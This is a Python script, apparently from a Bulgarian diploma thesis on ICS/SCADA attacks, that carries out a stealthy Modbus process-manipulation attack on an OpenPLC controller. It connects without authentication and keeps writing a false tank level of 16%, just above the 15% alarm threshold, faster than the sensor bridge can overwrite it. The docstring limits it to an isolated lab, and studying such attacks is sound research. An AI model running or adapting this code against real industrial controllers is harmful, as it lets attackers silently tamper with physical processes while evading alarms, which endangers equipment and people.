#!/usr/bin/env python3
"""
Атака 6, Фаза 2 — Прецизна стелт манипулация (T0836 Modify Parameter, T0855)
Тактика: TA0105 Impair Process Control.

Дипломна работа: "Симулиране и анализ на кибератаки срещу ICS/SCADA системи".
Изпълнение САМО в изолираната лабораторна мрежа върху собствения стенд.

Механизъм: използвайки прага 15% (известен от Фаза 1 / поведенчески анализ),
нападателят пише tank_level = 16% — ТОЧНО НАД прага. Резултат: манипулация
на процеса БЕЗ да се задейства критичната аларма. Стелт, за разлика от
грубата Атака 3 (която пишеше 0% и палеше аларма).

ЗАБЕЛЕЖКА за инструмента: baseline описанието ползва Scapy packet injection,
но OpenPLC изисква валидна TCP сесия, която raw Scapy пакет без handshake не
установява. Затова тук се използва pymodbus (пълна TCP сесия) за надеждна
доставка на стелт командата. Ефектът е идентичен;

Понеже bridge-ът презаписва tank_level всяка секунда, стелт стойността се
пише в БЪРЗ ЦИКЪЛ (по-бързо от bridge-а), за да остане ефектът траен.

Стартиране:
  python3 attack6_phase2_stealth.py stealth   # 16% — без аларма
  python3 attack6_phase2_stealth.py alarm      # 14% — с аларма (контраст)
  python3 attack6_phase2_stealth.py verify      # само чете, за проверка
"""

import sys
import time
from pymodbus.client import ModbusTcpClient

TARGET = "192.168.10.10"
PORT   = 502
UNIT   = 1
REG    = 0            # tank_level = holding register 0
STEALTH_VALUE = 16    # над прага 15% -> без аларма
ALARM_VALUE   = 14    # под прага 15% -> аларма (контраст)
LOOP_DELAY    = 0.2   # по-бързо от bridge-а (1s) -> ефектът "печели"


def read_state(client):
    rr = client.read_holding_registers(REG, count=3, device_id=UNIT)
    rc = client.read_coils(0, count=3, device_id=UNIT)
    if rr.isError() or rc.isError():
        return None
    return rr.registers, [int(b) for b in rc.bits[:3]]


def inject_loop(client, value, label):
    print("=" * 58)
    print(f"[{label}] Пиша tank_level = {value}% в цикъл (Ctrl+C за спиране)")
    print("=" * 58)
    n = 0
    try:
        while True:
            client.write_register(REG, value, device_id=UNIT)
            n += 1
            if n % 5 == 0:
                st = read_state(client)
                if st:
                    regs, coils = st
                    alarm = "АЛАРМА (red_led=1)" if coils[2] else "тихо (red_led=0)"
                    print(f"  [{n:4d}] level={regs[0]:3d}  pump={coils[0]} "
                          f"green={coils[1]} red={coils[2]}  -> {alarm}")
            time.sleep(LOOP_DELAY)
    except KeyboardInterrupt:
        print(f"\n[+] Спряно след {n} инжекции.")


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "stealth"
    client = ModbusTcpClient(TARGET, port=PORT, timeout=3)
    if not client.connect():
        print(f"[-] Не мога да се свържа с {TARGET}:{PORT}")
        return
    print(f"[+] Свързан към {TARGET}:{PORT} без автентикация\n")

    if mode == "verify":
        st = read_state(client)
        if st:
            regs, coils = st
            print(f"tank_level={regs[0]}  temp={regs[1]/10:.1f}  hum={regs[2]/10:.1f}")
            print(f"pump={coils[0]} green={coils[1]} red={coils[2]}")
    elif mode == "alarm":
        inject_loop(client, ALARM_VALUE, "КОНТРАСТ 14%")
    else:
        inject_loop(client, STEALTH_VALUE, "СТЕЛТ 16%")

    client.close()


if __name__ == "__main__":
    main()
